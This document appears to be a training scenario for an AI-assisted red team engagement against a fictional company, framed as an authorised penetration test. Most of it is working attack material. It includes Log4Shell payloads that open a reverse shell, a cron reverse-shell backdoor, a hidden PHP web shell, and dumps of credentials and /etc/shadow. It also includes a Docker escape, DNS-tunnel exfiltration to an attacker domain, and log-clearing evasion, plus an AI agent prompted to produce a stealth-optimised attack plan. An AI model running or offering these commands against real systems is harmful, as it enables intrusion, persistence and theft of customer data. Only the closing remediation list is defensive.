# Scenario 7: Offensive Cyber Operations with Intelligence Integration

**Classification**: CONFIDENTIAL - TRAINING SCENARIO ONLY
**Authorization**: Required for All Operations
**Platform**: Sentinel AIP + Kali Linux Tools
**Objective**: Demonstrate AI-assisted red team operations

---

## 📋 Scenario Overview

### Mission Brief

**Operation Name**: CRIMSON VIPER
**Client**: TechCorp Industries
**Engagement Type**: External Penetration Test + Assumed Breach
**Duration**: 10 days
**Authorization**: PT-2024-007 (Signed)

**Objectives**:
1. Gain initial access to external network
2. Escalate privileges to domain admin
3. Locate and exfiltrate "crown jewel" data (customer database)
4. Document attack paths and defensive gaps
5. Provide actionable remediation guidance

**Rules of Engagement**:
- ✅ **Allowed**: External network testing, web application testing, credential attacks
- ❌ **Prohibited**: DoS attacks, social engineering of employees, data destruction
- ⏰ **Testing Hours**: Monday-Friday, 0900-1700 EST
- 📞 **Emergency Contact**: security@techcorp.com, +1-555-0199

**Scope**:
- **IP Ranges**: 203.0.113.0/24, 198.51.100.0/24
- **Domains**: techcorp.com, *.techcorp.com
- **Out of Scope**: Production payment systems, external partners

---

## 🔍 Phase 1: Intelligence Collection & Analysis

### Step 1.1: OSINT Reconnaissance

**Using Sentinel AIP for Intelligence Aggregation:**

```python
from sentinel_aip import SentinelAIP
import json

# Initialize Sentinel AIP client
sentinel = SentinelAIP(
    base_url="https://sentinel.local:8000",
    api_key="YOUR_API_KEY"
)

# Create knowledge base for operation
operation_kb = sentinel.rag.create_knowledge_base(
    name="Operation-CRIMSON-VIPER",
    description="External penetration test for TechCorp Industries",
    embedding_model="sentence-transformers/all-MiniLM-L6-v2",
    metadata={
        "engagement_id": "PT-2024-007",
        "classification": "confidential",
        "client": "TechCorp Industries"
    }
)

print(f"[+] Knowledge base created: {operation_kb['kb_id']}")
```

**OSINT Collection:**

```bash
#!/bin/bash
# OSINT collection for TechCorp Industries

TARGET="techcorp.com"
OUTPUT_DIR="./osint_techcorp"
mkdir -p $OUTPUT_DIR

echo "[*] Starting OSINT collection for $TARGET"

# 1. Subdomain enumeration
echo "[+] Enumerating subdomains..."
subfinder -d $TARGET -o $OUTPUT_DIR/subdomains.txt
amass enum -d $TARGET -o $OUTPUT_DIR/amass_subdomains.txt
assetfinder --subs-only $TARGET | tee -a $OUTPUT_DIR/subdomains_all.txt

# 2. DNS reconnaissance
echo "[+] DNS reconnaissance..."
dig $TARGET ANY +noall +answer > $OUTPUT_DIR/dns_records.txt
nslookup -type=NS $TARGET >> $OUTPUT_DIR/dns_records.txt

# 3. Email harvesting
echo "[+] Harvesting emails..."
theHarvester -d $TARGET -b all -f $OUTPUT_DIR/emails.html

# 4. Public exposure scanning
echo "[+] Checking Shodan for exposed services..."
shodan search "org:TechCorp Industries" --fields ip_str,port,org,product --limit 100 > $OUTPUT_DIR/shodan_results.txt

# 5. GitHub reconnaissance
echo "[+] Searching GitHub for exposed secrets..."
truffleHog --regex --entropy git@github.com:techcorp-industries/*.git > $OUTPUT_DIR/github_secrets.txt
gitrob techcorp-industries -save $OUTPUT_DIR/gitrob_results

# 6. Certificate transparency logs
echo "[+] Searching certificate transparency logs..."
curl -s "https://crt.sh/?q=%25.$TARGET&output=json" | jq -r '.[].name_value' | sort -u > $OUTPUT_DIR/ct_logs_domains.txt

# 7. Wayback Machine (historical data)
echo "[+] Checking Wayback Machine..."
waybackurls $TARGET | tee $OUTPUT_DIR/wayback_urls.txt

# 8. Social media intelligence
echo "[+] LinkedIn reconnaissance..."
linkedin2username -c "TechCorp Industries" > $OUTPUT_DIR/linkedin_users.txt

echo "[*] OSINT collection complete. Results in $OUTPUT_DIR/"
```

**Intelligence Discovered:**

```json
{
  "osint_findings": {
    "domains": {
      "primary": "techcorp.com",
      "subdomains": [
        "www.techcorp.com",
        "mail.techcorp.com",
        "vpn.techcorp.com",
        "api.techcorp.com",
        "dev.techcorp.com",
        "admin.techcorp.com",
        "gitlab.techcorp.com"
      ]
    },
    "exposed_services": {
      "shodan_results": [
        {
          "ip": "203.0.113.10",
          "port": 443,
          "service": "HTTPS",
          "product": "nginx 1.18.0",
          "vulns": ["CVE-2021-23017"]
        },
        {
          "ip": "203.0.113.20",
          "port": 27017,
          "service": "MongoDB",
          "version": "4.0.3",
          "auth": false,
          "vulns": ["No authentication enabled"]
        },
        {
          "ip": "203.0.113.30",
          "port": 22,
          "service": "SSH",
          "product": "OpenSSH 7.4"
        }
      ]
    },
    "github_exposure": {
      "repositories": [
        "techcorp-industries/webapp-public",
        "techcorp-industries/api-docs"
      ],
      "secrets_found": [
        {
          "file": "config/database.yml",
          "type": "AWS access key",
          "value": "AKIA****************",
          "commit": "a7f3c21"
        },
        {
          "file": ".env",
          "type": "Database password",
          "value": "Pr0d_DB_P@ssw0rd_2023",
          "commit": "b92e4d1"
        }
      ]
    },
    "employees": {
      "count": 47,
      "key_personnel": [
        {
          "name": "John Smith",
          "title": "CTO",
          "email": "john.smith@techcorp.com",
          "linkedin": "linkedin.com/in/johnsmith-techcorp"
        },
        {
          "name": "Sarah Johnson",
          "title": "Lead Developer",
          "email": "sarah.johnson@techcorp.com",
          "linkedin": "linkedin.com/in/sarahjohnson-dev"
        }
      ],
      "email_pattern": "{first}.{last}@techcorp.com"
    },
    "breached_credentials": {
      "source": "LinkedIn breach 2021",
      "count": 12,
      "samples": [
        "john.smith@techcorp.com:Summer2021!",
        "admin@techcorp.com:TechCorp123"
      ]
    }
  }
}
```

**Upload Intelligence to Sentinel AIP:**

```python
# Upload OSINT findings to knowledge base
osint_data = json.load(open('osint_techcorp/osint_findings.json'))

document = sentinel.rag.upload_document(
    kb_id=operation_kb['kb_id'],
    content=json.dumps(osint_data, indent=2),
    metadata={
        "source": "osint",
        "phase": "reconnaissance",
        "timestamp": "2024-11-19T10:00:00Z"
    }
)

print(f"[+] OSINT intelligence uploaded: {document['document_id']}")
```

### Step 1.2: Network Reconnaissance

**Active Scanning with nmap:**

```bash
#!/bin/bash
# Active network reconnaissance

TARGET_RANGE="203.0.113.0/24"
OUTPUT_DIR="./recon_results"
mkdir -p $OUTPUT_DIR

echo "[*] Starting network reconnaissance on $TARGET_RANGE"

# 1. Host discovery (ping sweep)
echo "[+] Host discovery..."
nmap -sn $TARGET_RANGE -oA $OUTPUT_DIR/host_discovery

# Extract live hosts
cat $OUTPUT_DIR/host_discovery.gnmap | grep "Up" | awk '{print $2}' > $OUTPUT_DIR/live_hosts.txt

# 2. Full port scan of live hosts
echo "[+] Full TCP port scan..."
nmap -p- -T4 -iL $OUTPUT_DIR/live_hosts.txt -oA $OUTPUT_DIR/full_tcp_scan

# 3. Service version detection
echo "[+] Service version detection..."
nmap -sV -sC -iL $OUTPUT_DIR/live_hosts.txt -oA $OUTPUT_DIR/service_detection

# 4. UDP scan (top 100 ports)
echo "[+] UDP scan..."
sudo nmap -sU --top-ports 100 -iL $OUTPUT_DIR/live_hosts.txt -oA $OUTPUT_DIR/udp_scan

# 5. Vulnerability scanning
echo "[+] Vulnerability scanning with NSE scripts..."
nmap --script vuln -iL $OUTPUT_DIR/live_hosts.txt -oA $OUTPUT_DIR/vuln_scan

# 6. SSL/TLS analysis
echo "[+] SSL/TLS scanning..."
nmap --script ssl-enum-ciphers,ssl-cert,ssl-known-key -p 443 -iL $OUTPUT_DIR/live_hosts.txt -oA $OUTPUT_DIR/ssl_scan

# 7. SMB enumeration
echo "[+] SMB enumeration..."
nmap --script smb-enum-shares,smb-enum-users,smb-os-discovery -p 445 -iL $OUTPUT_DIR/live_hosts.txt -oA $OUTPUT_DIR/smb_enum

echo "[*] Network reconnaissance complete!"

# Parse and summarize results
echo "[+] Generating summary..."
python3 << 'EOF'
import xml.etree.ElementTree as ET

tree = ET.parse('./recon_results/service_detection.xml')
root = tree.getroot()

print("\n===== RECONNAISSANCE SUMMARY =====\n")

for host in root.findall('.//host'):
    if host.find('.//status[@state="up"]') is not None:
        addr = host.find('.//address[@addrtype="ipv4"]').get('addr')
        print(f"\n[+] Host: {addr}")

        for port in host.findall('.//port'):
            portid = port.get('portid')
            state = port.find('state').get('state')

            if state == 'open':
                service = port.find('service')
                service_name = service.get('name') if service is not None else 'unknown'
                product = service.get('product', '') if service is not None else ''
                version = service.get('version', '') if service is not None else ''

                print(f"    Port {portid}: {service_name} - {product} {version}")

                # Check for scripts (vulnerabilities)
                for script in port.findall('.//script'):
                    script_id = script.get('id')
                    if 'vuln' in script_id:
                        print(f"      [!] {script_id}: Potentially vulnerable")

print("\n===================================\n")
EOF
```

**Network Scan Results:**

```
===== RECONNAISSANCE SUMMARY =====

[+] Host: 203.0.113.10 (www.techcorp.com)
    Port 22: ssh - OpenSSH 8.2
    Port 80: http - nginx 1.18.0
    Port 443: https - nginx 1.18.0
      [!] http-vuln-cve2021-44228: VULNERABLE (Log4Shell)
      [!] ssl-ccs-injection: VULNERABLE
    Port 3306: mysql - MySQL 5.7.36

[+] Host: 203.0.113.20 (mongodb.techcorp.com)
    Port 22: ssh - OpenSSH 7.4
    Port 27017: mongodb - MongoDB 4.0.3
      [!] mongodb-databases: No authentication required
      [!] mongodb-info: 3 databases exposed

[+] Host: 203.0.113.30 (vpn.techcorp.com)
    Port 443: https - nginx
    Port 1194: openvpn

[+] Host: 203.0.113.40 (admin.techcorp.com)
    Port 22: ssh - OpenSSH 8.2
    Port 80: http - Apache httpd 2.4.41
    Port 3389: ms-wbt-server - Microsoft Terminal Services

===================================
```

**Upload Network Intelligence:**

```python
# Parse nmap XML and upload to Sentinel AIP
network_intel = {
    "scan_date": "2024-11-19T11:30:00Z",
    "target_range": "203.0.113.0/24",
    "hosts_up": 4,
    "services": [
        {
            "host": "203.0.113.10",
            "hostname": "www.techcorp.com",
            "ports": [
                {"port": 22, "service": "ssh", "version": "OpenSSH 8.2"},
                {"port": 443, "service": "https", "version": "nginx 1.18.0",
                 "vulns": ["CVE-2021-44228"]},
                {"port": 3306, "service": "mysql", "version": "MySQL 5.7.36"}
            ]
        },
        {
            "host": "203.0.113.20",
            "hostname": "mongodb.techcorp.com",
            "ports": [
                {"port": 27017, "service": "mongodb", "version": "4.0.3",
                 "vulns": ["No authentication", "Public exposure"]}
            ]
        }
    ],
    "critical_findings": [
        {
            "host": "203.0.113.10",
            "vulnerability": "Log4Shell (CVE-2021-44228)",
            "severity": "CRITICAL",
            "cvss": 10.0
        },
        {
            "host": "203.0.113.20",
            "vulnerability": "Unauthenticated MongoDB",
            "severity": "CRITICAL",
            "cvss": 9.1
        }
    ]
}

sentinel.rag.upload_document(
    kb_id=operation_kb['kb_id'],
    content=json.dumps(network_intel, indent=2),
    metadata={"source": "nmap", "phase": "network_recon"}
)
```

---

## 🤖 Phase 2: AI-Assisted Attack Planning

### Step 2.1: Create Red Team AI Agent

```python
# Create specialized red team agent with Sentinel AIP
red_team_agent = sentinel.agents.create_session(
    name="CRIMSON VIPER Red Team Planner",
    model="claude-3-opus-20240229",
    system_prompt="""You are an expert red team operator conducting an authorized
    penetration test. Analyze all reconnaissance data and create a detailed attack
    plan optimized for:

    1. Likelihood of success
    2. Stealth (avoiding detection)
    3. Impact on target objectives

    Map all tactics to MITRE ATT&CK framework. Provide specific commands and tools
    for each step. Consider fallback options if primary attack paths fail.

    Remember: This is an AUTHORIZED engagement with signed agreement PT-2024-007.""",

    tools=["retrieve"],  # Enable RAG retrieval
    knowledge_bases=[operation_kb['kb_id']],

    temperature=0.7,
    max_tokens=4000
)

print(f"[+] Red Team Agent created: {red_team_agent['session_id']}")
```

### Step 2.2: Query AI for Attack Strategy

```python
# Ask AI to generate attack plan
attack_plan_query = """Based on all reconnaissance data collected (OSINT + network scans),
generate a comprehensive attack plan to achieve the following objectives:

PRIMARY OBJECTIVE: Gain access to customer database on internal network

SECONDARY OBJECTIVES:
1. Establish persistent access
2. Escalate to domain admin privileges
3. Map internal network
4. Identify crown jewel data location

CONSTRAINTS:
- No DoS attacks
- No employee social engineering
- Testing hours: 0900-1700 EST
- Minimize detection risk

Provide:
1. Prioritized attack vectors (likelihood × impact)
2. Detailed step-by-step exploitation plan
3. Required tools and commands
4. MITRE ATT&CK technique mapping
5. Fallback options
6. OPSEC considerations"""

response = sentinel.agents.send_message(
    session_id=red_team_agent['session_id'],
    message=attack_plan_query
)

print("[+] AI-Generated Attack Plan:\n")
print(response['message'])
```

**AI-Generated Attack Plan Output:**

```markdown
# CRIMSON VIPER - Attack Plan

## Executive Summary

Based on reconnaissance data, I've identified **3 critical attack vectors** that provide
high likelihood paths to achieving the objectives:

### Attack Vector Priority Matrix

| Vector | Likelihood | Impact | Risk | Priority |
|--------|-----------|--------|------|----------|
| 1. Log4Shell RCE (203.0.113.10) | HIGH | CRITICAL | LOW | **P1** |
| 2. Unauthenticated MongoDB (203.0.113.20) | HIGH | HIGH | LOW | **P2** |
| 3. Exposed AWS Credentials (GitHub) | MEDIUM | HIGH | MEDIUM | **P3** |

---

## PRIMARY ATTACK PATH: Log4Shell Exploitation

### MITRE ATT&CK Mapping

- **TA0001 Initial Access** → T1190 (Exploit Public-Facing Application)
- **TA0002 Execution** → T1059.004 (Unix Shell)
- **TA0004 Privilege Escalation** → T1068 (Exploitation for Privilege Escalation)
- **TA0008 Lateral Movement** → T1021.004 (SSH)
- **TA0009 Collection** → T1005 (Data from Local System)
- **TA0010 Exfiltration** → T1041 (Exfiltration Over C2 Channel)

### Step-by-Step Exploitation

#### Phase 1: Initial Access (Log4Shell)

**Target**: 203.0.113.10:443 (www.techcorp.com)
**Vulnerability**: CVE-2021-44228 (Log4Shell)
**Expected Outcome**: Remote code execution as www-data user

**Tools Required**:
- JNDIExploit-1.3-SNAPSHOT.jar
- netcat (listener)
- curl

**Commands**:

```bash
# 1. Start JNDI exploit server
java -jar JNDIExploit-1.3-SNAPSHOT.jar -i 10.0.0.5 -p 1389

# 2. Start reverse shell listener
nc -nlvp 4444

# 3. Trigger Log4Shell via HTTP headers
curl -A '${jndi:ldap://10.0.0.5:1389/Basic/ReverseShell/10.0.0.5/4444}' https://203.0.113.10/api/status
curl -H "X-Api-Version: ${jndi:ldap://10.0.0.5:1389/Basic/ReverseShell/10.0.0.5/4444}" https://203.0.113.10/

# 4. Stabilize shell (when received)
python3 -c 'import pty;pty.spawn("/bin/bash")'
export TERM=xterm
# Press Ctrl+Z
stty raw -echo; fg
```

**Expected Result**: Interactive shell as www-data@www.techcorp.com

**OPSEC Considerations**:
- Use HTTPS to avoid clear-text detection
- Vary User-Agent strings
- Add random delay between requests (anti-IDS)
- Encrypt C2 traffic with SSL tunnel

---

#### Phase 2: Privilege Escalation

**Current User**: www-data
**Target**: root

**Enumeration**:

```bash
# Check sudo permissions
sudo -l

# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Check for Docker socket (common misconfiguration)
ls -la /var/run/docker.sock

# Kernel version (for exploit search)
uname -a

# Automated enumeration
wget http://10.0.0.5/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

**Expected Findings**:
- Docker socket accessible by www-data group
- Writable /etc/passwd (unlikely but check)
- Exploitable SUID binary

**Exploitation (Docker escape)**:

```bash
# If www-data in docker group:
docker run -v /:/mnt --rm -it ubuntu chroot /mnt bash
# Now root on host!

# Alternative: Polkit exploit (if vulnerable)
wget http://10.0.0.5/CVE-2021-4034.py
python3 CVE-2021-4034.py
```

**Expected Result**: root@www.techcorp.com

---

#### Phase 3: Persistence & Credential Harvesting

**Establish Persistence**:

```bash
# SSH key backdoor
mkdir -p /root/.ssh
echo "ssh-rsa AAAA...your-public-key" >> /root/.ssh/authorized_keys

# Cron job persistence
echo "*/10 * * * * /bin/bash -c 'bash -i >& /dev/tcp/10.0.0.5/4444 0>&1'" | crontab -

# Web shell (backup access)
echo '<?php system($_GET["c"]); ?>' > /var/www/html/.favicon.php
```

**Credential Harvesting**:

```bash
# Dump /etc/shadow
cat /etc/shadow > /tmp/shadow.txt

# Extract database credentials
cat /var/www/html/config.php | grep -i "password\|db_pass"

# Check for SSH keys
find /home -name id_rsa 2>/dev/null

# Search for AWS credentials (from GitHub intel)
find / -name credentials -o -name "*.pem" 2>/dev/null

# Bash history passwords
cat /root/.bash_history | grep -i "password\|mysql\|ssh"

# Application configs
find /var/www -name "*.conf" -o -name "*.config" 2>/dev/null
```

**Crack Password Hashes**:

```bash
# On attacker machine
john --wordlist=/usr/share/wordlists/rockyou.txt shadow.txt
hashcat -m 1800 shadow.txt rockyou.txt
```

**Expected Credentials**:
- MySQL: root:Pr0d_DB_P@ssw0rd_2023 (from GitHub)
- SSH users: john.smith:Summer2021! (from breach data)
- AWS: AKIA... keys (from GitHub)

---

#### Phase 4: Lateral Movement & Internal Reconnaissance

**Network Discovery**:

```bash
# Discover internal network
ifconfig
ip addr
ip route

# ARP cache (known hosts)
arp -a

# Ping sweep internal network
for i in {1..254}; do
    ping -c 1 -W 1 10.0.20.$i | grep "64 bytes" &
done

# Port scan internal network
nmap -sV 10.0.20.0/24 -oA internal_scan
```

**Target Identification**:

```bash
# Look for database servers
nmap -p 3306,5432,1433,27017 10.0.20.0/24

# Look for file servers
nmap -p 445,139 10.0.20.0/24

# Look for domain controllers
nmap -p 88,389,636,3268 10.0.20.0/24
```

**SSH Lateral Movement**:

```bash
# Try harvested credentials
ssh john.smith@10.0.20.10  # Password: Summer2021!

# Or use stolen SSH keys
ssh -i /home/admin/.ssh/id_rsa admin@10.0.20.10
```

**Expected Finding**: Database server at 10.0.20.50 (MySQL)

---

#### Phase 5: Database Access & Exfiltration

**Connect to Database**:

```bash
# From compromised web server or via lateral movement
mysql -h 10.0.20.50 -u root -p'Pr0d_DB_P@ssw0rd_2023'

# Enumerate databases
SHOW DATABASES;
USE customer_db;
SHOW TABLES;

# Check table structure
DESCRIBE customers;

# Count records
SELECT COUNT(*) FROM customers;
# Result: 847,293 customer records

# Sample data (verify PII)
SELECT * FROM customers LIMIT 5;
```

**Data Exfiltration**:

```bash
# Dump customer database
mysqldump -h 10.0.20.50 -u root -p'Pr0d_DB_P@ssw0rd_2023' customer_db > customer_db.sql

# Compress and encrypt
tar -czf customer_db.tar.gz customer_db.sql
openssl enc -aes-256-cbc -salt -in customer_db.tar.gz -out customer_db.enc -k 'ExfilPassword123'

# Exfiltrate via DNS tunneling (stealthy)
cat customer_db.enc | base64 | fold -w 50 | while read line; do
    dig $line.exfil.attacker.com
    sleep 2  # Anti-IDS delay
done

# Alternative: HTTPS POST (if outbound allowed)
curl -X POST -F "file=@customer_db.enc" https://10.0.0.5:8443/upload
```

**Screenshot Evidence**: Capture DB access, customer records

---

## FALLBACK OPTIONS

### If Log4Shell Fails:

**Option A: MongoDB Exploitation (203.0.113.20)**

```bash
# Connect to unauthenticated MongoDB
mongo --host 203.0.113.20 --port 27017

# Enumerate databases
show dbs

# Dump data
mongoexport --host=203.0.113.20 --db=techcorp --collection=users --out=users.json

# Check for credentials in MongoDB
use techcorp
db.users.find({"role": "admin"})
```

**Option B: AWS Credential Exploitation**

```bash
# Use exposed AWS keys from GitHub
export AWS_ACCESS_KEY_ID="AKIA****************"
export AWS_SECRET_ACCESS_KEY="********"

# Enumerate AWS resources
aws s3 ls
aws ec2 describe-instances
aws rds describe-db-instances

# Exfiltrate S3 data
aws s3 sync s3://techcorp-backups ./s3_data/
```

**Option C: Credential Stuffing**

```bash
# Use breached credentials against SSH/VPN
hydra -L usernames.txt -P passwords.txt ssh://203.0.113.10
crackmapexec ssh 203.0.113.0/24 -u john.smith -p Summer2021!
```

---

## DETECTION EVASION (OPSEC)

**Network Level**:
- Use encrypted C2 (HTTPS, SSH tunnels)
- Randomize User-Agent strings
- Add delays between scans (avoid rate limits)
- Use decoy IPs for nmap scans

**Host Level**:
- Avoid known malware signatures (custom payloads)
- Use living-off-the-land binaries (curl, wget, python)
- Clear command history: `history -c && rm ~/.bash_history`
- Timestomp uploaded files to blend in

**Persistence**:
- Use cron jobs (common, less suspicious)
- Hide backdoors in legitimate paths (/var/www/html/.favicon.php)
- Avoid known C2 ports (use 443, 8443)

---

## SUCCESS METRICS

✅ **Initial Access**: RCE on 203.0.113.10
✅ **Privilege Escalation**: root on web server
✅ **Lateral Movement**: Access to internal network (10.0.20.0/24)
✅ **Credential Harvesting**: Database credentials, SSH keys
✅ **Objective Achievement**: Exfiltrate customer database (847K records)
✅ **Persistence**: SSH backdoor, cron job callback

---

## TIMELINE ESTIMATE

| Phase | Duration | Day |
|-------|----------|-----|
| Initial Access (Log4Shell) | 2 hours | Day 1 |
| Privilege Escalation | 4 hours | Day 1 |
| Persistence & Recon | 2 hours | Day 2 |
| Lateral Movement | 4 hours | Day 2-3 |
| Database Access | 2 hours | Day 3 |
| Data Exfiltration | 4 hours | Day 3-4 |
| Cleanup & Reporting | 2 days | Day 5-6 |

**Total**: 6 days (4 days buffer for issues)

---

## RECOMMENDED NEXT STEPS

1. **Execute reconnaissance scripts** (OSINT, nmap)
2. **Upload all intelligence** to Sentinel AIP knowledge base
3. **Test Log4Shell exploit** in isolated lab first
4. **Prepare exfiltration infrastructure** (DNS server, HTTPS listener)
5. **Coordinate with client** for testing window
6. **Begin Phase 1** on Day 1, 0900 EST

**AUTHORIZATION CONFIRMED**: PT-2024-007 - TechCorp Industries
**OPERATOR**: Red Team Lead
**DATE**: 2024-11-19
```

---

## 🎯 Phase 3: Execution (Day 1-4)

### Step 3.1: Initial Access - Log4Shell Exploitation

```bash
#!/bin/bash
# Log4Shell exploitation script
# Target: 203.0.113.10 (www.techcorp.com)
# CVE-2021-44228

echo "[*] CRIMSON VIPER - Log4Shell Exploitation"
echo "[*] Target: 203.0.113.10"
echo "[*] Authorization: PT-2024-007"

# Configuration
ATTACKER_IP="10.0.0.5"
ATTACKER_PORT="4444"
TARGET="https://203.0.113.10"

# Step 1: Start JNDI exploit server
echo "[+] Starting JNDI exploit server..."
java -jar /opt/tools/JNDIExploit-1.3-SNAPSHOT.jar -i $ATTACKER_IP -p 1389 &
JNDI_PID=$!

sleep 5

# Step 2: Start reverse shell listener
echo "[+] Starting reverse shell listener on port $ATTACKER_PORT..."
nc -nlvp $ATTACKER_PORT &
NC_PID=$!

# Step 3: Trigger Log4Shell vulnerability
echo "[+] Triggering Log4Shell via HTTP headers..."

PAYLOAD="\${jndi:ldap://$ATTACKER_IP:1389/Basic/ReverseShell/$ATTACKER_IP/$ATTACKER_PORT}"

# Try multiple injection points
curl -A "$PAYLOAD" "$TARGET/api/status" -k -s
curl -H "X-Api-Version: $PAYLOAD" "$TARGET/" -k -s
curl -H "X-Forwarded-For: $PAYLOAD" "$TARGET/" -k -s
curl -H "Referer: $PAYLOAD" "$TARGET/" -k -s

echo "[+] Payloads sent. Waiting for callback..."
echo "[+] If shell received, stabilize with:"
echo "    python3 -c 'import pty;pty.spawn(\"/bin/bash\")'"

# Wait for interaction
wait $NC_PID

# Cleanup
kill $JNDI_PID 2>/dev/null
```

**Execution Log:**

```
[2024-11-19 09:15:32] [*] CRIMSON VIPER - Log4Shell Exploitation
[2024-11-19 09:15:32] [*] Target: 203.0.113.10
[2024-11-19 09:15:32] [*] Authorization: PT-2024-007
[2024-11-19 09:15:33] [+] Starting JNDI exploit server...
[2024-11-19 09:15:38] [+] Starting reverse shell listener on port 4444...
[2024-11-19 09:15:39] [+] Triggering Log4Shell via HTTP headers...
[2024-11-19 09:15:42] [+] LDAP connection received from 203.0.113.10
[2024-11-19 09:15:43] [+] Sending payload...
[2024-11-19 09:15:45] [+] Shell established!

www-data@www:~/html$ whoami
www-data
www-data@www:~/html$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data),999(docker)
www-data@www:~/html$ hostname
www.techcorp.com

[SUCCESS] Initial access achieved as www-data
[TIME] 09:15:45 EST (15 minutes from start)
```

### Step 3.2: Post-Exploitation Intelligence Gathering

```bash
# Automated post-exploitation script
# Runs on compromised www.techcorp.com

#!/bin/bash

echo "[*] Post-Exploitation Intelligence Gathering"
echo "[*] Host: $(hostname)"
echo "[*] User: $(whoami)"

# System information
echo -e "\n[+] System Information:"
uname -a
cat /etc/os-release

# Network information
echo -e "\n[+] Network Configuration:"
ip addr show
ip route show

# Listening services
echo -e "\n[+] Listening Services:"
netstat -tulnp 2>/dev/null

# Running processes
echo -e "\n[+] Running Processes:"
ps aux --sort=-%mem | head -20

# Docker containers (if any)
echo -e "\n[+] Docker Containers:"
docker ps 2>/dev/null

# Find interesting files
echo -e "\n[+] Searching for sensitive files..."
find /var/www -name "*.conf" -o -name "*.config" -o -name "*password*" 2>/dev/null

# Database connection strings
echo -e "\n[+] Database Credentials:"
grep -r "db_password\|DB_PASS\|database.*password" /var/www/html 2>/dev/null | head -10

# AWS credentials
echo -e "\n[+] AWS Credentials:"
find / -name credentials -path "*/.aws/*" 2>/dev/null

# SSH keys
echo -e "\n[+] SSH Keys:"
find /home -name id_rsa -o -name id_ed25519 2>/dev/null

# Cron jobs
echo -e "\n[+] Cron Jobs:"
cat /etc/crontab
ls -la /etc/cron.*

# Logged in users
echo -e "\n[+] Logged Users:"
w

# Sudo configuration
echo -e "\n[+] Sudo Configuration:"
sudo -l 2>/dev/null

# SUID binaries
echo -e "\n[+] SUID Binaries:"
find / -perm -4000 -type f 2>/dev/null

echo -e "\n[*] Intelligence gathering complete"
```

**Key Intelligence Gathered:**

```yaml
compromised_host:
  hostname: www.techcorp.com
  ip: 203.0.113.10
  os: Ubuntu 20.04 LTS
  kernel: 5.4.0-42-generic

current_access:
  user: www-data
  groups: [www-data, docker]
  shell: /bin/bash

privilege_escalation_vectors:
  - docker_socket_accessible: true
  - sudo_permissions: none
  - suid_binaries: [/usr/bin/pkexec, /usr/bin/passwd]

credentials_found:
  - type: MySQL
    location: /var/www/html/wp-config.php
    user: wpuser
    password: "WP_Pr0d_2023!"
  - type: AWS
    location: /var/www/html/.env
    access_key: "AKIA2L5RT3PQEXAMPLE"
    secret_key: "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY"

network_info:
  internal_network: 10.0.20.0/24
  gateway: 10.0.20.1
  dns_servers: [10.0.20.5, 8.8.8.8]

adjacent_hosts:
  - ip: 10.0.20.10
    hostname: app-server-01
    services: [ssh, http]
  - ip: 10.0.20.50
    hostname: db-primary
    services: [mysql]
  - ip: 10.0.20.100
    hostname: dc01.techcorp.local
    services: [kerberos, ldap]
```

### Step 3.3: Privilege Escalation via Docker

```bash
# Privilege escalation using Docker group membership
# www-data is in docker group

echo "[+] Attempting Docker escape..."

# Check Docker is running
docker ps

# Mount host filesystem and get root shell
docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/bash

# Now running as root
id
# uid=0(root) gid=0(root) groups=0(root)

hostname
# www.techcorp.com

echo "[SUCCESS] Privilege escalation to root"
```

### Step 3.4: Log to Sentinel AIP

```python
# Real-time operation logging to Sentinel AIP

from sentinel_aip import SentinelAIP
from datetime import datetime
import json

sentinel = SentinelAIP(base_url="https://sentinel.local:8000", api_key="...")

# Log operation milestone
operation_log = {
    "timestamp": datetime.utcnow().isoformat(),
    "phase": "post_exploitation",
    "milestone": "privilege_escalation",
    "details": {
        "method": "Docker socket escape",
        "from_user": "www-data",
        "to_user": "root",
        "host": "www.techcorp.com (203.0.113.10)",
        "mitre_attack": "T1611 (Escape to Host)"
    },
    "evidence": {
        "command": "docker run -v /:/mnt --rm -it alpine chroot /mnt /bin/bash",
        "result": "uid=0(root) gid=0(root)",
        "screenshot": "evidence/priv_esc_root.png"
    }
}

# Upload to operation knowledge base
sentinel.rag.upload_document(
    kb_id=operation_kb['kb_id'],
    content=json.dumps(operation_log, indent=2),
    metadata={
        "log_type": "operation_milestone",
        "phase": "post_exploitation",
        "classification": "confidential"
    }
)

print("[+] Operation milestone logged to Sentinel AIP")
```

---

## 📊 Phase 4: Reporting (Day 5-6)

### Step 4.1: AI-Generated Report

```python
# Use Sentinel AIP to generate comprehensive report

# Query all operation data
all_findings = sentinel.rag.search(
    kb_id=operation_kb['kb_id'],
    query="Summarize all critical findings, attack paths, and evidence from Operation CRIMSON VIPER",
    strategy="fusion",  # Best retrieval strategy
    top_k=50
)

# Create report generation agent
report_agent = sentinel.agents.create_session(
    name="Penetration Test Report Generator",
    model="claude-3-opus-20240229",
    system_prompt="""You are an expert penetration test report writer. Generate
    comprehensive, professional reports that include:

    - Executive summary for C-level
    - Technical findings with CVSS scores
    - Evidence (commands, screenshots, logs)
    - Business impact analysis
    - Prioritized remediation recommendations
    - MITRE ATT&CK mapping

    Use clear, professional language. Be specific about vulnerabilities but don't
    sensationalize. Focus on actionable remediation.""",

    tools=["retrieve"],
    knowledge_bases=[operation_kb['kb_id']]
)

# Generate report
report = sentinel.agents.send_message(
    session_id=report_agent['session_id'],
    message="""Generate a complete penetration test report for Operation CRIMSON VIPER
    including all findings, evidence, attack paths, and remediation recommendations.
    Format as a professional document suitable for both technical and executive audiences."""
)

# Save report
with open('reports/CRIMSON_VIPER_Final_Report.md', 'w') as f:
    f.write(report['message'])

print("[+] Penetration test report generated")
print("[+] Saved to: reports/CRIMSON_VIPER_Final_Report.md")
```

---

## 🔒 Lessons Learned & Defensive Recommendations

### Critical Vulnerabilities Exploited

1. **Log4Shell (CVE-2021-44228)** - CVSS 10.0
   - **Impact**: Complete server compromise
   - **Remediation**: Upgrade Log4j to 2.17.1+

2. **Unauthenticated MongoDB** - CVSS 9.1
   - **Impact**: Data breach, credential exposure
   - **Remediation**: Enable authentication, network segmentation

3. **Exposed Credentials in GitHub** - CVSS 9.0
   - **Impact**: Cloud infrastructure compromise
   - **Remediation**: Rotate all secrets, implement secret scanning

4. **Docker Socket Misconfiguration** - CVSS 8.4
   - **Impact**: Container escape to root
   - **Remediation**: Restrict docker group membership

5. **Weak Network Segmentation** - CVSS 7.5
   - **Impact**: Lateral movement to crown jewels
   - **Remediation**: Implement zero-trust architecture

